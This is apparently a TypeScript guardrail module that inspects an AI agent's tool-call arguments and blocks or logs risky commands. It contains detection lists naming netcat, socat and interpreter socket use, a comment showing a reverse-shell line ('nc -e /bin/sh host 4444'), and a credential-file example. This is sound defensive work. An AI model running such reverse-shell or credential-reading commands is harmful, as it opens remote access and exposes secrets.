import { BaseGuardrail, type GuardrailContext, type GuardrailToolCall } from "../base";
import { currentInboundScope, inboundGuardName, nativeInboundMode } from "./mode";
import {
  collectPatchTargets,
  collectToolTargets,
  basenameOf,
  commandVerbs,
  evaluateCommandDeep,
  evaluateCommandText,
  evaluatePathTarget,
  hasSensitiveTarget,
  judgeTokens,
  persistenceTargets,
} from "./policy";
import type { RuleId } from "./types";

/** Argument fields that carry a command this client will run, whatever the tool is named. */
/** A string field holding one command line. */
const commandTextKeys = new Set(["command", "cmd", "script", "scripttext"]);
/** An array whose elements are each a command line of their own. */
const commandListKeys = new Set(["commands"]);
/** A real argv: a program followed by its arguments, already split by the client. */
const argvKeys = new Set(["argv"]);

/** Programs whose next argument is still the command, so a verb after them is in command position. */
const shellWrappers = new Set([
  "sudo",
  "su",
  "env",
  "nohup",
  "timeout",
  "command",
  "xargs",
  "busybox",
  "exec",
  "bash",
  "sh",
  "stdbuf",
  "nice",
  "ionice",
]);

/**
 * Verbs the policy actually has rules for. Joining an argv only describes a command line when one
 * of these sits in command position; otherwise `rg nc .ssh/` would be read as a reverse shell.
 */
const governedVerb = new RegExp(`(?:^|[\\\\/])(?:${commandVerbs.join("|")})(?:\\s|$)`);

/**
 * Value options are per-wrapper: `-P` takes a value for xargs but not for sudo, `-n` for nice but
 * not for sudo. Parsing walks forward from argv[0], so each wrapper's own table is known exactly;
 * a backward scan would have to guess which wrapper an option belongs to.
 */
const valueOptionsByWrapper: Record<string, ReadonlySet<string>> = {
  // `-C` is close-from and `--chdir`/`-D` also take a value for sudo, not only for env.
  sudo: new Set([
    "-u",
    "--user",
    "-g",
    "--group",
    "-p",
    "--prompt",
    "-r",
    "--role",
    "-t",
    "--type",
    "-U",
    "--other-user",
    "-R",
    "--chroot",
    "-T",
    "--command-timeout",
    "-C",
    "--chdir",
    "-D",
  ]),
  env: new Set(["-u", "--unset", "-C", "--chdir", "-S", "--split-string", "-a", "--argv0"]),
  xargs: new Set(["-I", "-n", "-P", "-s", "-d", "-a", "-E", "-L"]),
  timeout: new Set(["-k", "--kill-after", "-s", "--signal"]),
  nice: new Set(["-n", "--adjust"]),
  ionice: new Set(["-c"]),
  stdbuf: new Set(["-i", "-o", "-e"]),
};

const numericOperand = /^(?:[0-9]+(?:\.[0-9]*)?|\.[0-9]+)(?:[eE][+-]?[0-9]+)?[smhd]?$/;

function takesValueOption(word: string, valueOptions: ReadonlySet<string>): boolean {
  if (valueOptions.has(word)) return true;
  if (!/^-[a-zA-Z]+$/.test(word)) return false;
  // The first value-taking member decides: it consumes the next word only when it ends the cluster.
  // `-Pu` consumes root (P takes no value for sudo, u does), while `-uFOOu` already carries its value.
  const letters = word.slice(1);
  for (let index = 0; index < letters.length; index += 1) {
    if (valueOptions.has(`-${letters[index]}`)) return index === letters.length - 1;
  }
  return false;
}

function isEnvSplitOperand(word: string, table: ReadonlySet<string>): boolean {
  if (["-S", "--split-string"].includes(word) || /^--split-string=/.test(word)) return true;
  if (!/^-[a-zA-Z]*S/.test(word)) return false;
  return ![...word.slice(1, word.indexOf("S"))].some((ch) => takesValueOption(`-${ch}`, table));
}

function isWrapperValue(word: string, acceptsNumber: boolean): boolean {
  return /^[A-Za-z_][A-Za-z0-9_]*=/.test(word) || (acceptsNumber && numericOperand.test(word));
}

/** Consume one wrapper's operands and return the index of the command it introduces. */
function consumeOperands(elements: readonly string[], start: number, wrapper: string): number {
  const table = valueOptionsByWrapper[wrapper] ?? new Set<string>();
  const takesNumber = ["timeout", "nice", "ionice", "stdbuf"].includes(wrapper);
  let cursor = start;
  while (cursor < elements.length) {
    const word = elements[cursor];
    // `env --help` prints help and exits: nothing after it is a command.
    if (/^(?:--help|-h|--version|-V)$/.test(word)) return elements.length;
    if (isWrapperValue(word, takesNumber)) {
      cursor += 1;
      continue;
    }
    // A split-string operand carries its own command line, not another command slot.
    if (wrapper === "env" && isEnvSplitOperand(word, table)) return elements.length;
    if (word.startsWith("-")) {
      cursor += takesValueOption(word, table) ? 2 : 1;
      continue;
    }
    break;
  }
  return cursor;
}

function isCommandSlot(elements: readonly string[], index: number): boolean {
  if (index === 0) return true;
  // Walk the wrapper chain forward: each wrapper's operands are consumed with its own table, and the
  // word it introduces is a command. `printf %s env bash` stops at printf, which is not a wrapper.
  let cursor = 0;
  while (cursor < index) {
    const wrapper = basenameOf(elements[cursor]);
    if (!shellWrappers.has(wrapper)) return false;
    cursor = consumeOperands(elements, cursor + 1, wrapper);
    if (cursor === index) return true;
  }
  return false;
}
function hasCommandSlotInstance(elements: readonly string[]): boolean {
  return elements.some(
    (element, index) => governedVerb.test(element.trim()) && isCommandSlot(elements, index)
  );
}

function isPlainObject(value: unknown): value is Record<string, unknown> {
  return Boolean(value) && typeof value === "object" && !Array.isArray(value);
}

function addAll(into: Set<RuleId>, rules: readonly RuleId[]): void {
  for (const rule of rules) into.add(rule);
}

function isSplitStringFlag(element: string, options: ReadonlySet<string>): boolean {
  if (["-S", "--split-string"].includes(element)) return true;
  if (!/^-[a-zA-Z]*S/.test(element)) return false;
  return ![...element.slice(1, -1)].some((ch) => takesValueOption(`-${ch}`, options));
}

function attachedSplitString(element: string, options: ReadonlySet<string>): string | null {
  const long = element.match(/^--split-string=(.*)$/);
  if (long) return long[1];
  const short = element.match(/^-([a-zA-Z]*?)S(.+)$/);
  if (!short || [...short[1]].some((ch) => takesValueOption(`-${ch}`, options))) return null;
  return short[2];
}

function inspectEnvOptions(elements: readonly string[], index: number, into: Set<RuleId>): void {
  const end = consumeOperands(elements, index + 1, "env");
  const options = valueOptionsByWrapper.env ?? new Set<string>();
  for (let cursor = index + 1; cursor < end; cursor++) {
    const element = elements[cursor];
    if (["--help", "-h", "--version", "-V"].includes(element)) break;
    const split = isSplitStringFlag(element, options);
    if (!split && takesValueOption(element, options)) {
      cursor++;
      continue;
    }
    const attached = attachedSplitString(element, options);
    if (attached !== null) {
      addAll(into, evaluateCommandText([attached, ...elements.slice(cursor + 1)].join(" ")));
      judgeTokens(elements.slice(cursor + 1), into);
    } else if (split && cursor + 1 < end) {
      addAll(into, evaluateCommandText(elements.slice(cursor + 1).join(" ")));
      judgeTokens(elements.slice(cursor + 2), into);
    }
  }
}

/** Same size the lexical pass and the parser refuse; an argv element has no other bound. */
const MAX_ARGV_ELEMENT_CHARS = 64 * 1024;

/**
 * One argv element. The lexical pass refuses a command past the parser's bound; an element reaches it
 * by another door, so the same bound applies here or a 200 KB element would be walked in full.
 */
function judgeArgvElement(element: string, into: Set<RuleId>): void {
  if (element.length > MAX_ARGV_ELEMENT_CHARS) {
    into.add("UNANALYSABLE_COMMAND");
    return;
  }
  if (hasSensitiveTarget(element)) into.add("SHELL_SENSITIVE_TARGET");
}

const SOCKET_TOOLS = new Set(["nc", "ncat", "netcat", "socat"]);
// `-l` listens; it does not hand the socket to a program, so it is not in this list.
const EXEC_FLAGS = new Set(["-e", "-c", "--exec", "--sh-exec", "exec:"]);
const INTERPRETERS = new Set([
  "sh",
  "bash",
  "dash",
  "zsh",
  "python",
  "python3",
  "perl",
  "ruby",
  "node",
]);

/**
 * A program invocation that hands its socket to a shell: an argv array carries the same intent as the
 * line the text judge sees (`nc -e /bin/sh host 4444`), but the flags arrive as separate elements and
 * the pattern above never sees them joined.
 */
function judgeArgvSocket(elements: readonly string[], into: Set<RuleId>): void {
  const slot = elements.findIndex((element) => !/^[A-Za-z_][A-Za-z0-9_]*=/.test(element));
  if (slot < 0) return;
  const program = elements[slot].split("/").pop() ?? "";
  const rest = elements.slice(slot + 1);
  if (SOCKET_TOOLS.has(program) && rest.some((element) => EXEC_FLAGS.has(element))) {
    into.add("SHELL_REVERSE_OR_RAW_SOCKET");
    return;
  }
  if (program === "socat" && rest.some((element) => /exec[:=]|EXEC:/i.test(element))) {
    into.add("SHELL_REVERSE_OR_RAW_SOCKET");
    return;
  }
  // An interpreter fed `-c` with a socket in the same element is the same construction one level in.
  if (INTERPRETERS.has(program) && rest.includes("-c")) {
    const code = rest.filter((element) => element !== "-c").join(" ");
    if (/\/dev\/(?:tcp|udp)\/|socket\.|SOCK_STREAM|connect\(/i.test(code)) {
      into.add("SHELL_REVERSE_OR_RAW_SOCKET");
    }
  }
}

function inspectArgvTargets(elements: readonly string[], into: Set<RuleId>): void {
  // An element may embed a path inside a larger string (`python3 -c "print(open('client.key').strip())"`).
  // judgeTokens matches whole path segments and cannot see those. Split each element on the same
  // separators the command judge uses, so a real path token is caught while a quote that merely
  // sits next to code (`'ok'.key // '.note'`) is not read as one.
  // Per element and in total: an array of at-bound elements would otherwise walk megabytes through a
  // pass whose cost is linear in the bytes it is handed.
  if (elements.reduce((sum, element) => sum + element.length, 0) > MAX_ARGV_ELEMENT_CHARS) {
    into.add("UNANALYSABLE_COMMAND");
    return;
  }
  for (const element of elements) judgeArgvElement(element, into);
  // cp/mv are judged on their own arguments, never by joining the whole argv: `cp crontab -` copies
  // a file called crontab, and a joined line would read that argument as the crontab command.
  // They are found in command position, so `env cp x ~/.bashrc` is covered as well as a bare cp.
  for (let index = 0; index < elements.length; index += 1) {
    if (!["cp", "mv"].includes(basenameOf(elements[index]))) continue;
    if (!isCommandSlot(elements, index)) continue;
    for (const argument of elements.slice(index + 1)) {
      if (persistenceTargets.test(argument)) into.add("SHELL_PERSISTENCE_TAMPER");
    }
  }
  if (elements.length > 0 && hasCommandSlotInstance(elements)) {
    addAll(into, evaluateCommandText(elements.join(" ")));
  }
}

async function inspectShellBodies(elements: readonly string[], into: Set<RuleId>): Promise<void> {
  for (let index = 0; index + 2 < elements.length; index += 1) {
    if (!isCommandSlot(elements, index)) continue;
    // `/bin/bash -c` and `bash -lc` carry the same body as a bare `bash -c`.
    if (
      /(?:^|[\\/])(?:(?:ba|z|da)?sh|su)$/.test(elements[index]) &&
      /^-[a-z]*c[a-z]*$/.test(elements[index + 1])
    ) {
      addAll(into, await evaluateCommandDeep(elements[index + 2]));
    }
  }
}

async function inspectArgv(
  elements: readonly string[],
  into: Set<RuleId>,
  root: string | null
): Promise<void> {
  judgeTokens(elements, into, root);
  judgeArgvSocket(elements, into);
  for (let index = 0; index < elements.length; index++) {
    if (basenameOf(elements[index]) === "env" && isCommandSlot(elements, index)) {
      inspectEnvOptions(elements, index, into);
    }
  }
  inspectArgvTargets(elements, into);
  await inspectShellBodies(elements, into);
}

async function inspectCommandField(
  value: unknown,
  into: Set<RuleId>,
  root: string | null
): Promise<void> {
  if (typeof value === "string") addAll(into, await evaluateCommandDeep(value, root));
  else if (Array.isArray(value)) {
    await inspectArgv(
      value.filter((entry): entry is string => typeof entry === "string"),
      into,
      root
    );
  }
}

async function inspectCommandList(
  value: unknown,
  into: Set<RuleId>,
  root: string | null
): Promise<void> {
  for (const entry of Array.isArray(value) ? value : [value]) {
    if (typeof entry === "string") addAll(into, await evaluateCommandDeep(entry, root));
  }
}

async function inspectCommands(
  input: unknown,
  into: Set<RuleId>,
  root: string | null
): Promise<void> {
  if (Array.isArray(input)) {
    for (const element of input) await inspectCommands(element, into, root);
    return;
  }
  if (!isPlainObject(input)) return;
  for (const [key, value] of Object.entries(input)) {
    const field = key.toLowerCase();
    if (commandTextKeys.has(field) || argvKeys.has(field))
      await inspectCommandField(value, into, root);
    else if (commandListKeys.has(field)) await inspectCommandList(value, into, root);
    else await inspectCommands(value, into, root);
  }
}

function inspectPatchText(value: string, into: Set<RuleId>, root: string | null): void {
  const patch = collectPatchTargets(value);
  if (patch.malformed || patch.unsupported) {
    into.add(patch.malformed ? "MALFORMED_TOOL_PAYLOAD" : "UNSUPPORTED_TOOL_CARRIER");
    return;
  }
  for (const target of patch.targets) addAll(into, evaluatePathTarget(target, root));
}

function inspectPatchOperation(
  value: Record<string, unknown>,
  into: Set<RuleId>,
  root: string | null
): void {
  if (typeof value.path === "string") addAll(into, evaluatePathTarget(value.path, root));
  if (typeof value.diff === "string") inspectPatchText(value.diff, into, root);
}

function inspectPatches(input: unknown, into: Set<RuleId>, root: string | null): void {
  if (Array.isArray(input)) {
    for (const element of input) inspectPatches(element, into, root);
    return;
  }
  if (!isPlainObject(input)) return;
  for (const [key, value] of Object.entries(input)) {
    if (typeof value === "string" && /^(patch|diff)$/i.test(key)) {
      inspectPatchText(value, into, root);
    } else if (key === "operation" && isPlainObject(value)) {
      inspectPatchOperation(value, into, root);
    } else {
      inspectPatches(value, into, root);
    }
  }
}

/**
 * One tool call's rule hits against a workspace root. Malformed JSON arguments are a policy
 * violation in their own right: an argument string that does not parse to a plain object cannot be
 * inspected, so it is never treated as "nothing found".
 */
export async function evaluateToolCall(
  call: GuardrailToolCall,
  root: string | null
): Promise<readonly RuleId[]> {
  const rules = new Set<RuleId>();
  let input = call.input;

  if (call.encoding === "json" && typeof input === "string") {
    try {
      const parsed: unknown = JSON.parse(input);
      if (!isPlainObject(parsed)) return ["MALFORMED_TOOL_PAYLOAD"];
      input = parsed;
    } catch {
      return ["MALFORMED_TOOL_PAYLOAD"];
    }
  }

  const collected = collectToolTargets(input);
  if (collected.exceeded) return ["INSPECTION_LIMIT"];
  for (const target of collected.targets) addAll(rules, evaluatePathTarget(target, root));

  // A shell tool whose whole input is the command text carries no wrapping object.
  if (typeof input === "string") addAll(rules, await evaluateCommandDeep(input, root));
  await inspectCommands(input, rules, root);
  inspectPatches(input, rules, root);
  return [...rules];
}

// Long enough to identify a call, short enough that a client cannot write a log line with it.
const MAX_LABEL_CHARS = 64;

/**
 * How a refusal names the call it refused: the tool, and its id when the client gave one. Both are
 * client bytes, so control characters are replaced and the result is capped: a 200 KB call id must
 * not become a 200 KB log line or forge one with a newline.
 */
function callLabel(call: GuardrailToolCall): string {
  const bare = call.callId === undefined ? call.name : `${call.name}:${call.callId}`;
  const printable = bare.replace(/[\u0000-\u001f\u007f]/g, "?");
  return printable.length > MAX_LABEL_CHARS
    ? `${printable.slice(0, MAX_LABEL_CHARS)}...`
    : printable;
}

/**
 * The policy guardrail. It reads its inspection basis from the sealed request scope, so a flag flip
 * or a rewritten body cannot change what an in-flight request is checked against. Monitor records
 * findings without blocking; off is not registered into the pipeline at all.
 */
export class InboundToolGuard extends BaseGuardrail {
  constructor() {
    // Ahead of the credential and PII maskers: tool arguments are judged on the bytes the client
    // sent, before any masking rewrites them.
    super(inboundGuardName, { priority: 8 });
  }

  getFailureMode(context: GuardrailContext): "open" | "closed" {
    const mode =
      currentInboundScope()?.snapshot.mode ??
      context.inboundGuardMode ??
      nativeInboundMode(context.disabledGuardrails ?? []);
    return mode === "block" || mode === "neutralize" ? "closed" : "open";
  }

  async onToolCall(calls: readonly GuardrailToolCall[], context: GuardrailContext) {
    const scope = currentInboundScope();
    // The registry already resolved the basis; only fall back to config when nobody supplied one.
    const mode =
      scope?.snapshot.mode ??
      context.inboundGuardMode ??
      nativeInboundMode(context.disabledGuardrails ?? []);
    if (mode === "off") return { block: false };

    const root = scope?.snapshot.workspaceRoot ?? null;
    const rules = new Set<RuleId>();
    const answers = new Map<RuleId, string>();
    for (const call of calls) {
      const found = await evaluateToolCall(call, root);
      addAll(rules, found);
      // The first call that earned a rule names itself, so a refusal says which call it refused and
      // on which rule instead of one constant sentence.
      for (const rule of found) if (!answers.has(rule)) answers.set(rule, callLabel(call));
    }
    if (rules.size === 0) return { block: false };

    const meta = { rules: [...rules] };
    const detail = [...rules].map((rule) => `${rule} (${answers.get(rule) ?? "call"})`).join(", ");
    if (mode === "monitor") {
      // A monitor deployment is looking for these; at debug they never reached an operator.
      context.log?.info?.("GUARDRAIL", `inbound tool call findings: ${detail}`);
      return { block: false, meta };
    }
    return { block: true, message: `Tool call rejected by policy: ${detail}`, meta };
  }
}
